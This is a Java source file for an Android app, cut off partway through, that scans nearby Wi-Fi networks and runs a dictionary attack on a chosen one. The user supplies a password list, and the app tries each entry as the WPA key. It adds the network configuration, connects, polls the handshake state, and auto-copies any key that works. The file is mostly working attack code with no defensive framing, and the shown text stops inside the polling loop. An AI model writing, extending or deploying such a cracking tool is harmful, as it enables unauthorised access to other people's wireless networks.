package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.NetworkRequest;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.SupplicantState;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.OpenableColumns;
import android.text.Editable;
import android.text.TextUtils;
import android.text.TextWatcher;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.ViewGroup;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashSet;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int FILE_PICK = 200;

    // ─── PALETTE ───────────────────────────────────────────────
    private static final int BG        = 0xFF0A0A0C;
    private static final int SURFACE   = 0xFF111113;
    private static final int CARD      = 0xFF1C1C1E;
    private static final int CARD_ALT  = 0xFF222224;
    private static final int DIVIDER   = 0xFF2C2C2E;
    private static final int TXT       = 0xFFE5E5EA;
    private static final int TXT_DIM   = 0xFF8E8E93;
    private static final int TXT_DARK  = 0xFF636366;
    private static final int ACCENT    = 0xFF0A84FF;
    private static final int GREEN     = 0xFF30D158;
    private static final int RED       = 0xFFFF453A;
    private static final int ORANGE    = 0xFFFF9F0A;
    private static final int CYAN      = 0xFF64D2FF;
    private static final int PURPLE    = 0xFFBF5AF2;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    // layout
    private ScrollView mainScroll;
    private LinearLayout mainLayout;

    // network selector
    private TextView selectorLabel, selectorArrow;
    private View selectorCard;
    private boolean networksExpanded = false;
    private int networkCardStartIndex;
    private int networkCardCount = 0;

    // editor
    private EditText editorField;
    private TextView lineCountLabel;

    // attack
    private TextView timerLabel, progressText, ppsLabel;
    private ProgressBar progressBar;
    private TextView startBtnLabel;
    private TextView resultLabel;
    private View resultCard;
    private View statsRow;

    // password rows
    private List<View> passwordRows = new ArrayList<>();
    private List<TextView> statusLabels = new ArrayList<>();

    // state
    private String selectedSSID = null;
    private String selectedBSSID = null;
    private String originalSSID = null;
    private List<String> wordlist = new ArrayList<>();

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private volatile boolean running = false;
    private volatile boolean stopRequested = false;
    private boolean legacyBlocked = false;
    private long startTime = 0;
    private int currentIndex = 0;
    private List<String> foundPasswords = new ArrayList<>();
    private boolean autoCopy = true;

    // speed
    private int speedMode = 2;
    private static final int[] POLL_MS_MODES   = {400, 250, 150};
    private static final int[] MAX_POLLS_MODES = {10,  7,   5};
    private static final String[] SPEED_NAMES  = {"عادي", "سريع", "خارق"};
    private static final int[] SPEED_COLORS    = {ACCENT, ORANGE, RED};

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);

        if (Build.VERSION.SDK_INT >= 21) {
            getWindow().setStatusBarColor(BG);
            getWindow().setNavigationBarColor(BG);
        }

        try {
            android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
            if (wi != null && wi.getSSID() != null) {
                originalSSID = wi.getSSID().replace("\"", "");
                if ("<unknown ssid>".equals(originalSSID)) originalSSID = null;
            }
        } catch (Exception ignored) {}

        try {
            setContentView(buildUI());
            requestPerms();
        } catch (Exception e) {
            TextView err = new TextView(this);
            err.setText("Error: " + e.getMessage());
            err.setTextColor(RED);
            err.setPadding(40, 200, 40, 40);
            err.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
            setContentView(err);
        }
    }

    private void requestPerms() {
        List<String> p = new ArrayList<>();
        p.add(Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) p.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        boolean need = false;
        for (String s : p) if (checkSelfPermission(s) != PackageManager.PERMISSION_GRANTED) { need = true; break; }
        if (need) requestPermissions(p.toArray(new String[0]), PERM_REQ);
    }

    @Override
    public void onRequestPermissionsResult(int r, String[] p, int[] g) {
        if (r == PERM_REQ) { /* ready */ }
    }

    // ═══════════════════════════════════════════════════════════
    //  BUILD UI — single page, all direct children on mainLayout
    // ═══════════════════════════════════════════════════════════

    private View buildUI() {
        mainScroll = new ScrollView(this);
        mainScroll.setBackgroundColor(BG);
        mainScroll.setFillViewport(true);

        mainLayout = new LinearLayout(this);
        mainLayout.setOrientation(LinearLayout.VERTICAL);

        // ── HEADER ─────────────────────────────────────────────
        TextView title = label("idk677", 24, TXT, true);
        title.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        title.setPadding(dp(20), dp(48), dp(20), dp(16));
        title.setGravity(Gravity.CENTER);
        title.setLetterSpacing(0.15f);
        mainLayout.addView(title, matchWrap());

        // ── NETWORK SELECTOR CARD ──────────────────────────────
        LinearLayout sel = hStack();
        sel.setBackground(roundRect(CARD, dp(14)));
        sel.setPadding(dp(16), dp(14), dp(16), dp(14));
        sel.setGravity(Gravity.CENTER_VERTICAL);
        sel.setClickable(true);
        LinearLayout.LayoutParams selLp = matchWrap();
        selLp.leftMargin = dp(16); selLp.rightMargin = dp(16); selLp.bottomMargin = dp(4);
        mainLayout.addView(sel, selLp);
        selectorCard = sel;

        TextView wifiIco = label("((·))", 14, ACCENT, true);
        wifiIco.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams wiLp = wrapWrap(); wiLp.rightMargin = dp(12);
        sel.addView(wifiIco, wiLp);

        selectorLabel = label("اختر شبكة", 15, TXT_DIM, true);
        sel.addView(selectorLabel, new LinearLayout.LayoutParams(0, wrap(), 1f));

        selectorArrow = label("▾", 16, TXT_DIM, true);
        sel.addView(selectorArrow, wrapWrap());

        sel.setOnClickListener(v -> toggleNetworks());

        // ── network cards get inserted after this index ────────
        networkCardStartIndex = mainLayout.getChildCount();

        // ── SPEED ROW ──────────────────────────────────────────
        LinearLayout speedRow = hStack();
        speedRow.setGravity(Gravity.CENTER);
        speedRow.setPadding(dp(16), dp(10), dp(16), dp(4));

        for (int i = 0; i < 3; i++) {
            final int mode = i;
            TextView btn = label(SPEED_NAMES[i], 13, mode == speedMode ? 0xFF000000 : SPEED_COLORS[i], true);
            btn.setPadding(dp(18), dp(8), dp(18), dp(8));
            btn.setBackground(pill(mode == speedMode ? SPEED_COLORS[i] : (SPEED_COLORS[i] & 0x20FFFFFF), dp(14)));
            btn.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams bLp = new LinearLayout.LayoutParams(0, wrap(), 1f);
            if (i > 0) bLp.leftMargin = dp(8);
            btn.setOnClickListener(vv -> { if (!running) { speedMode = mode; rebuildSpeedRow(speedRow); } });
            btn.setTag("speed_" + i);
            speedRow.addView(btn, bLp);
        }
        mainLayout.addView(speedRow, matchWrap());

        // ── START BUTTON ───────────────────────────────────────
        startBtnLabel = label("ابدأ الفحص", 17, 0xFF000000, true);
        startBtnLabel.setGravity(Gravity.CENTER);
        startBtnLabel.setPadding(dp(20), dp(16), dp(20), dp(16));
        startBtnLabel.setBackground(pill(GREEN, dp(16)));
        startBtnLabel.setOnClickListener(v -> onStartStop());
        LinearLayout.LayoutParams stLp = matchWrap();
        stLp.leftMargin = dp(16); stLp.rightMargin = dp(16); stLp.topMargin = dp(10);
        mainLayout.addView(startBtnLabel, stLp);

        // ── AUTO-COPY TOGGLE ───────────────────────────────────
        LinearLayout copyRow = hStack();
        copyRow.setPadding(dp(20), dp(10), dp(20), dp(2));
        copyRow.setGravity(Gravity.CENTER_VERTICAL);

        TextView copyLbl = label("نسخ تلقائي", 12, TXT_DIM, false);
        copyRow.addView(copyLbl, new LinearLayout.LayoutParams(0, wrap(), 1f));

        TextView copyToggle = label("●", 18, GREEN, true);
        copyToggle.setTag("toggle_on");
        copyToggle.setOnClickListener(vv -> {
            autoCopy = !autoCopy;
            copyToggle.setText(autoCopy ? "●" : "○");
            copyToggle.setTextColor(autoCopy ? GREEN : TXT_DARK);
        });
        copyRow.addView(copyToggle, wrapWrap());
        mainLayout.addView(copyRow, matchWrap());

        // ── STATS ROW (hidden until attack) ────────────────────
        LinearLayout sr = hStack();
        sr.setPadding(dp(16), dp(8), dp(16), dp(2));
        sr.setGravity(Gravity.CENTER_VERTICAL);
        timerLabel = label("0.0s", 12, TXT_DIM, true);
        timerLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        sr.addView(timerLabel);
        ppsLabel = label("", 11, PURPLE, true);
        ppsLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams ppsLp = wrapWrap(); ppsLp.leftMargin = dp(8);
        sr.addView(ppsLabel, ppsLp);
        View spacer = new View(this);
        sr.addView(spacer, new LinearLayout.LayoutParams(0, 1, 1f));
        progressText = label("0/0", 12, TXT_DIM, true);
        progressText.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        sr.addView(progressText);
        statsRow = sr;
        mainLayout.addView(sr, matchWrap());
        statsRow.setVisibility(View.GONE);

        // progress bar (hidden)
        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100); progressBar.setProgress(0);
        LinearLayout.LayoutParams prgLp = matchWrap();
        prgLp.height = dp(3); prgLp.leftMargin = dp(16); prgLp.rightMargin = dp(16);
        mainLayout.addView(progressBar, prgLp);
        progressBar.setVisibility(View.GONE);

        // result card (hidden)
        LinearLayout rc = hStack();
        rc.setBackground(roundRect(GREEN, dp(14)));
        rc.setPadding(dp(16), dp(14), dp(16), dp(14));
        rc.setGravity(Gravity.CENTER);
        resultLabel = label("", 15, 0xFF000000, true);
        resultLabel.setGravity(Gravity.CENTER);
        rc.addView(resultLabel, new LinearLayout.LayoutParams(0, wrap(), 1f));
        resultCard = rc;
        LinearLayout.LayoutParams rcLp = matchWrap();
        rcLp.leftMargin = dp(16); rcLp.rightMargin = dp(16); rcLp.topMargin = dp(8);
        mainLayout.addView(rc, rcLp);
        resultCard.setVisibility(View.GONE);
        resultCard.setOnClickListener(v -> {
            String txt = resultLabel.getText().toString();
            if (txt.contains("\n")) {
                String pw = txt.substring(txt.indexOf('\n') + 1).trim();
                if (!pw.isEmpty()) {
                    ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                    if (cm != null) { cm.setPrimaryClip(ClipData.newPlainText("pw", pw)); Toast.makeText(this, "تم النسخ", Toast.LENGTH_SHORT).show(); }
                }
            }
        });

        // ── DIVIDER ────────────────────────────────────────────
        View edDiv = makeDivider();
        LinearLayout.LayoutParams edDivLp = matchWrap();
        edDivLp.height = dp(1); edDivLp.topMargin = dp(14); edDivLp.bottomMargin = dp(10);
        mainLayout.addView(edDiv, edDivLp);

        // ── PASSWORD EDITOR ────────────────────────────────────
        LinearLayout edHdr = hStack();
        edHdr.setPadding(dp(20), dp(0), dp(16), dp(8));
        edHdr.setGravity(Gravity.CENTER_VERTICAL);

        TextView edTitle = label("كلمات المرور", 15, TXT, true);
        edHdr.addView(edTitle, new LinearLayout.LayoutParams(0, wrap(), 1f));

        TextView fileBtn = chipBtn("ملف", ACCENT, 0x200A84FF);
        fileBtn.setOnClickListener(v -> pickFile());
        edHdr.addView(fileBtn);

        TextView pasteBtn = chipBtn("لصق", CYAN, 0x2064D2FF);
        LinearLayout.LayoutParams pbLp = wrapWrap(); pbLp.leftMargin = dp(5);
        pasteBtn.setOnClickListener(v -> pasteFromClipboard());
        edHdr.addView(pasteBtn, pbLp);

        TextView clearBtn = chipBtn("حذف", RED, 0x20FF453A);
        LinearLayout.LayoutParams cbLp = wrapWrap(); cbLp.leftMargin = dp(5);
        clearBtn.setOnClickListener(v -> { editorField.setText(""); updateLineCount(); });
        edHdr.addView(clearBtn, cbLp);

        mainLayout.addView(edHdr, matchWrap());

        // the editor
        editorField = new EditText(this);
        GradientDrawable edBg = roundRect(SURFACE, dp(12));
        edBg.setStroke(dp(1), DIVIDER);
        editorField.setBackground(edBg);
        editorField.setTextColor(TXT);
        editorField.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        editorField.setTypeface(Typeface.MONOSPACE);
        editorField.setHint("ادخل كلمات المرور . . .\nكل سطر = كلمة مرور");
        editorField.setHintTextColor(TXT_DARK);
        editorField.setGravity(Gravity.TOP | Gravity.RIGHT);
        editorField.setPadding(dp(16), dp(14), dp(16), dp(14));
        editorField.setMinLines(8);
        editorField.setMaxLines(12);
        editorField.setInputType(android.text.InputType.TYPE_CLASS_TEXT
                | android.text.InputType.TYPE_TEXT_FLAG_MULTI_LINE
                | android.text.InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS);
        editorField.setVerticalScrollBarEnabled(true);
        editorField.setOverScrollMode(View.OVER_SCROLL_ALWAYS);
        editorField.setLineSpacing(dp(2), 1f);
        editorField.addTextChangedListener(new TextWatcher() {
            public void beforeTextChanged(CharSequence s, int a, int b, int c) {}
            public void onTextChanged(CharSequence s, int a, int b, int c) {}
            public void afterTextChanged(Editable e) { updateLineCount(); }
        });
        editorField.setOnTouchListener((v, event) -> {
            if (event.getAction() == MotionEvent.ACTION_DOWN || event.getAction() == MotionEvent.ACTION_MOVE)
                v.getParent().requestDisallowInterceptTouchEvent(true);
            if (event.getAction() == MotionEvent.ACTION_UP || event.getAction() == MotionEvent.ACTION_CANCEL)
                v.getParent().requestDisallowInterceptTouchEvent(false);
            return false;
        });
        LinearLayout.LayoutParams edLp = matchWrap();
        edLp.leftMargin = dp(16); edLp.rightMargin = dp(16);
        mainLayout.addView(editorField, edLp);

        // line count
        lineCountLabel = label("0 سطر", 11, TXT_DARK, true);
        lineCountLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        lineCountLabel.setPadding(dp(20), dp(6), dp(20), dp(6));
        mainLayout.addView(lineCountLabel, matchWrap());

        // ── PASSWORD ROWS inserted here (dynamic) ──────────────

        // bottom spacer
        View bs = new View(this);
        mainLayout.addView(bs, new LinearLayout.LayoutParams(match(), dp(80)));

        mainScroll.addView(mainLayout, new ScrollView.LayoutParams(match(), wrap()));
        return mainScroll;
    }

    // ═══════════════════════════════════════════════════════════
    //  NETWORK SELECTOR — expand / collapse
    // ═══════════════════════════════════════════════════════════

    private void toggleNetworks() {
        if (running) return;
        if (networksExpanded) {
            collapseNetworks();
        } else {
            selectorArrow.setText("▴");
            networksExpanded = true;
            startScan();
        }
    }

    private void collapseNetworks() {
        for (int i = 0; i < networkCardCount; i++) mainLayout.removeViewAt(networkCardStartIndex);
        networkCardCount = 0;
        networksExpanded = false;
        selectorArrow.setText("▾");
    }

    private void selectNetwork(ScanResult r) {
        selectedSSID = r.SSID;
        selectedBSSID = r.BSSID;
        selectorLabel.setText(r.SSID);
        selectorLabel.setTextColor(TXT);
        selectorCard.setBackground(roundRect(CARD_ALT, dp(14)));
        collapseNetworks();
    }

    // ═══════════════════════════════════════════════════════════
    //  SCAN
    // ═══════════════════════════════════════════════════════════

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) {
            Toast.makeText(this, "الواي فاي مطفي", Toast.LENGTH_SHORT).show();
            return;
        }
        registerReceiver(new BroadcastReceiver() {
            @Override public void onReceive(Context ctx, Intent i) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                runOnUiThread(() -> showNetworks());
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));
        if (!wifiManager.startScan()) handler.postDelayed(this::showNetworks, 500);
    }

    private void showNetworks() {
        if (!networksExpanded) return;

        List<ScanResult> results;
        try { results = wifiManager.getScanResults(); } catch (SecurityException e) { return; }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            if (r.SSID == null || r.SSID.isEmpty()) continue;
            ScanResult ex = best.get(r.SSID);
            if (ex == null || r.level > ex.level) best.put(r.SSID, r);
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        // remove old cards
        for (int i = 0; i < networkCardCount; i++) mainLayout.removeViewAt(networkCardStartIndex);

        int idx = networkCardStartIndex;
        for (ScanResult r : filtered) {
            LinearLayout card = hStack();
            card.setBackground(roundRect(CARD, dp(12)));
            card.setPadding(dp(14), dp(12), dp(14), dp(12));
            card.setGravity(Gravity.CENTER_VERTICAL);
            card.setClickable(true);

            int bars = WifiManager.calculateSignalLevel(r.level, 5);
            TextView sig = label(sigBars(bars), 13, sigColor(bars), true);
            sig.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            LinearLayout.LayoutParams sigLp = wrapWrap(); sigLp.rightMargin = dp(10);
            card.addView(sig, sigLp);

            // info col — hStack > vStack is safe (proven in earlier builds)
            LinearLayout col = new LinearLayout(this);
            col.setOrientation(LinearLayout.VERTICAL);
            col.addView(label(r.SSID, 14, TXT, true), matchWrap());

            String sec = getSec(r);
            boolean isSel = r.SSID.equals(selectedSSID);
            TextView detail = label(sec + " · " + r.frequency + "MHz", 10, isSel ? GREEN : TXT_DIM, false);
            LinearLayout.LayoutParams dLp = matchWrap(); dLp.topMargin = dp(1);
            col.addView(detail, dLp);
            card.addView(col, new LinearLayout.LayoutParams(0, wrap(), 1f));

            if (isSel) {
                TextView check = label("✓", 16, GREEN, true);
                card.addView(check, wrapWrap());
            }

            final ScanResult sr = r;
            card.setOnClickListener(v -> selectNetwork(sr));

            LinearLayout.LayoutParams cLp = matchWrap();
            cLp.bottomMargin = dp(4); cLp.leftMargin = dp(12); cLp.rightMargin = dp(12);
            mainLayout.addView(card, idx, cLp);
            idx++;
        }
        networkCardCount = filtered.size();
    }

    // ═══════════════════════════════════════════════════════════
    //  EDITOR
    // ═══════════════════════════════════════════════════════════

    private void updateLineCount() {
        String text = editorField.getText().toString().trim();
        if (text.isEmpty()) { lineCountLabel.setText("0 سطر"); lineCountLabel.setTextColor(TXT_DARK); return; }
        int count = 0;
        for (String line : text.split("\\n")) { if (!line.trim().isEmpty()) count++; }
        lineCountLabel.setText(count + " سطر");
        lineCountLabel.setTextColor(count > 0 ? ACCENT : TXT_DARK);
    }

    private void pasteFromClipboard() {
        ClipboardManager clip = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (clip == null || !clip.hasPrimaryClip()) { Toast.makeText(this, "الحافظة فارغة", Toast.LENGTH_SHORT).show(); return; }
        ClipData cd = clip.getPrimaryClip();
        if (cd == null || cd.getItemCount() == 0) return;
        CharSequence text = cd.getItemAt(0).getText();
        if (text == null || text.length() == 0) return;
        String current = editorField.getText().toString();
        if (!current.trim().isEmpty() && !current.endsWith("\n")) current += "\n";
        editorField.setText(current + text.toString());
        editorField.setSelection(editorField.getText().length());
        updateLineCount();
        Toast.makeText(this, "تم اللصق", Toast.LENGTH_SHORT).show();
    }

    private void loadEditorToWordlist() {
        wordlist.clear();
        LinkedHashSet<String> unique = new LinkedHashSet<>();
        for (String line : editorField.getText().toString().split("\\n")) {
            line = line.trim(); if (!line.isEmpty()) unique.add(line);
        }
        wordlist.addAll(unique);
    }

    // ═══════════════════════════════════════════════════════════
    //  PASSWORD LIST — rows directly on mainLayout
    // ═══════════════════════════════════════════════════════════

    private void buildPasswordList() {
        for (View row : passwordRows) mainLayout.removeView(row);
        passwordRows.clear();
        statusLabels.clear();

        int insertIndex = mainLayout.getChildCount() - 1; // before bottom spacer

        for (int i = 0; i < wordlist.size(); i++) {
            LinearLayout row = hStack();
            row.setPadding(dp(12), dp(7), dp(12), dp(7));
            row.setGravity(Gravity.CENTER_VERTICAL);
            if (i % 2 == 0) row.setBackgroundColor(0x08FFFFFF);

            TextView num = label(String.valueOf(i + 1), 10, TXT_DARK, true);
            num.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            num.setGravity(Gravity.CENTER);
            row.addView(num, lp(dp(28), wrap()));

            TextView pass = label(wordlist.get(i), 12, TXT, false);
            pass.setTypeface(Typeface.MONOSPACE);
            pass.setSingleLine(true);
            pass.setEllipsize(TextUtils.TruncateAt.END);
            row.addView(pass, new LinearLayout.LayoutParams(0, wrap(), 1f));

            TextView status = label("·", 12, TXT_DARK, true);
            status.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            status.setGravity(Gravity.END);
            row.addView(status, lp(dp(50), wrap()));

            statusLabels.add(status);
            mainLayout.addView(row, insertIndex, matchWrap());
            passwordRows.add(row);
            insertIndex++;
        }

        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
        progressText.setText("0/" + wordlist.size());
    }

    // ═══════════════════════════════════════════════════════════
    //  SPEED
    // ═══════════════════════════════════════════════════════════

    private void rebuildSpeedRow(LinearLayout speedRow) {
        for (int i = 0; i < 3; i++) {
            View btn = speedRow.findViewWithTag("speed_" + i);
            if (btn instanceof TextView) {
                ((TextView) btn).setTextColor(i == speedMode ? 0xFF000000 : SPEED_COLORS[i]);
                btn.setBackground(pill(i == speedMode ? SPEED_COLORS[i] : (SPEED_COLORS[i] & 0x20FFFFFF), dp(14)));
            }
        }
    }

    // ═══════════════════════════════════════════════════════════
    //  START / STOP
    // ═══════════════════════════════════════════════════════════

    private void onStartStop() {
        if (running) { stopRequested = true; startBtnLabel.setText("جاري الإيقاف..."); return; }

        if (selectedSSID == null) {
            Toast.makeText(this, "اختر شبكة", Toast.LENGTH_SHORT).show();
            mainScroll.smoothScrollTo(0, 0);
            return;
        }
        loadEditorToWordlist();
        if (wordlist.isEmpty()) {
            Toast.makeText(this, "أدخل كلمات مرور", Toast.LENGTH_SHORT).show();
            return;
        }

        if (networksExpanded) collapseNetworks();

        buildPasswordList();

        for (TextView tv : statusLabels) { tv.setText("·"); tv.setTextColor(TXT_DARK); }
        resultCard.setVisibility(View.GONE);
        statsRow.setVisibility(View.VISIBLE);
        progressBar.setVisibility(View.VISIBLE);

        running = true;
        stopRequested = false;
        legacyBlocked = false;
        currentIndex = 0;
        startTime = System.currentTimeMillis();
        startBtnLabel.setText("إيقاف");
        startBtnLabel.setBackground(pill(RED, dp(16)));
        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
        ppsLabel.setText("");

        handler.post(new Runnable() {
            @Override public void run() {
                if (!running) return;
                float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
                timerLabel.setText(String.format("%.1fs", elapsed));
                if (currentIndex > 0 && elapsed > 0) ppsLabel.setText(String.format("%.1f/s", currentIndex / elapsed));
                handler.postDelayed(this, 200);
            }
        });

        handler.postDelayed(() -> {
            if (!passwordRows.isEmpty()) mainScroll.smoothScrollTo(0, passwordRows.get(0).getTop() - dp(80));
        }, 300);

        runNext();
    }

    private void runNext() {
        if (stopRequested || currentIndex >= wordlist.size()) {
            handler.post(() -> finishCheck(false, null));
            return;
        }

        final int idx = currentIndex;
        final String pass = wordlist.get(idx);

        handler.post(() -> {
            if (idx < statusLabels.size()) {
                statusLabels.get(idx).setText("⟫");
                statusLabels.get(idx).setTextColor(ORANGE);
            }
            progressBar.setProgress(idx + 1);
            progressText.setText((idx + 1) + "/" + wordlist.size());
            if (idx < passwordRows.size()) {
                View child = passwordRows.get(idx);
                mainScroll.smoothScrollTo(0, Math.max(0, child.getTop() - dp(100)));
            }
        });

        tryPassword(selectedSSID, pass, success -> {
            handler.post(() -> {
                if (idx < statusLabels.size()) {
                    if (success) {
                        statusLabels.get(idx).setText("✔");
                        statusLabels.get(idx).setTextColor(0xFFFFFFFF);
                        // highlight entire row green
                        if (idx < passwordRows.size()) {
                            passwordRows.get(idx).setBackground(roundRect(GREEN, dp(8)));
                            // make all text in row white
                            ViewGroup row = (ViewGroup) passwordRows.get(idx);
                            for (int c = 0; c < row.getChildCount(); c++) {
                                View child = row.getChildAt(c);
                                if (child instanceof TextView) ((TextView) child).setTextColor(0xFFFFFFFF);
                            }
                        }
                    } else {
                        statusLabels.get(idx).setText("✕");
                        statusLabels.get(idx).setTextColor(0xFF48484A);
                    }
                }
            });
            if (success) handler.post(() -> finishCheck(true, pass));
            else { currentIndex++; runNext(); }
        });
    }

    private void finishCheck(boolean found, String password) {
        running = false;
        float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
        timerLabel.setText(String.format("%.1fs", elapsed));
        startBtnLabel.setText("ابدأ الفحص");
        startBtnLabel.setBackground(pill(GREEN, dp(16)));

        if (found && password != null) {
            foundPasswords.add(password);
            resultCard.setVisibility(View.GONE);

            if (autoCopy) {
                try { ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE); if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("pw", password)); } catch (Exception ignored) {}
                Toast.makeText(this, "✔ " + password, Toast.LENGTH_LONG).show();
            } else {
                Toast.makeText(this, "✔ تم العثور", Toast.LENGTH_LONG).show();
            }
            try { Vibrator vib = (Vibrator) getSystemService(VIBRATOR_SERVICE); if (vib != null) { if (Build.VERSION.SDK_INT >= 26) vib.vibrate(VibrationEffect.createOneShot(300, VibrationEffect.DEFAULT_AMPLITUDE)); else vib.vibrate(300); } } catch (Exception ignored) {}

            // scroll to the found row
            int foundIdx = wordlist.indexOf(password);
            if (foundIdx >= 0 && foundIdx < passwordRows.size())
                mainScroll.smoothScrollTo(0, Math.max(0, passwordRows.get(foundIdx).getTop() - dp(80)));
        } else if (stopRequested) {
            resultLabel.setText("تم الإيقاف عند " + currentIndex + "/" + wordlist.size());
            resultCard.setBackground(roundRect(CARD_ALT, dp(14)));
            resultLabel.setTextColor(TXT);
            resultCard.setVisibility(View.VISIBLE);
        } else {
            resultLabel.setText("✕ لم يتم العثور");
            resultCard.setBackground(roundRect(CARD_ALT, dp(14)));
            resultLabel.setTextColor(TXT);
            resultCard.setVisibility(View.VISIBLE);
        }
        reconnectOriginal();
    }

    @SuppressWarnings("deprecation")
    private void reconnectOriginal() {
        if (originalSSID == null) return;
        try {
            List<WifiConfiguration> configs = wifiManager.getConfiguredNetworks();
            if (configs != null) {
                String quoted = "\"" + originalSSID + "\"";
                for (WifiConfiguration c : configs) {
                    if (quoted.equals(c.SSID)) { wifiManager.enableNetwork(c.networkId, true); wifiManager.reconnect(); break; }
                }
            }
        } catch (Exception ignored) {}
    }

    // ═══════════════════════════════════════════════════════════
    //  WIFI ENGINE
    // ═══════════════════════════════════════════════════════════

    private interface PassCB { void onResult(boolean ok); }
    private interface LegacyCB { void onResult(Boolean ok); }

    private void tryPassword(String ssid, String pass, PassCB cb) {
        if (!legacyBlocked) {
            tryLegacyQuiet(ssid, pass, result -> {
                if (result != null) { cb.onResult(result); return; }
                legacyBlocked = true;
                if (Build.VERSION.SDK_INT >= 29) trySpecifier(ssid, pass, cb);
                else cb.onResult(false);
            });
        } else if (Build.VERSION.SDK_INT >= 29) {
            trySpecifier(ssid, pass, cb);
        } else cb.onResult(false);
    }

    @SuppressWarnings("deprecation")
    private void tryLegacyQuiet(String ssid, String pass, LegacyCB cb) {
        try {
            List<WifiConfiguration> existing = wifiManager.getConfiguredNetworks();
            if (existing != null) {
                String quoted = "\"" + ssid + "\"";
                for (WifiConfiguration c : existing) { if (quoted.equals(c.SSID)) wifiManager.removeNetwork(c.networkId); }
            }
        } catch (SecurityException ignored) {}

        WifiConfiguration cfg = new WifiConfiguration();
        cfg.SSID = "\"" + ssid + "\"";
        cfg.preSharedKey = "\"" + pass + "\"";
        cfg.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.RSN);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.WPA);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.CCMP);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.TKIP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.CCMP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.TKIP);

        int id = wifiManager.addNetwork(cfg);
        if (id == -1) { cb.onResult(null); return; }

        wifiManager.disconnect();
        if (!wifiManager.enableNetwork(id, true)) { wifiManager.removeNetwork(id); cb.onResult(null); return; }
        wifiManager.reconnect();

        final int pollMs = POLL_MS_MODES[speedMode];
        final int maxPolls = MAX_POLLS_MODES[speedMode];
        final int netId = id;

        new Thread(() -> {
            boolean connected = false;
            boolean handshakeSeen = false;

            for (int poll = 0; poll < maxPolls; poll++) {
                try { Thread.sleep(pollMs); } catch (InterruptedException e) { break; }
                if (stopRequested) break;

                try {
                    android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                    if (wi != null) {
                        SupplicantState ss = wi.getSupplicantState();
                        if (ss == SupplicantState.FOUR_WAY_HANDSHAKE || ss == SupplicantState.GROUP_HANDSHAKE
                                || ss == SupplicantState.ASSOCIATING || ss == SupplicantState.ASSOCIATED) handshakeSeen = true;
                        if (handshakeSeen && (ss == SupplicantState.DISCONNECTED || ss == SupplicantState.INACTIVE)) break;
                        if (ss == SupplicantState.COMPLETED) {
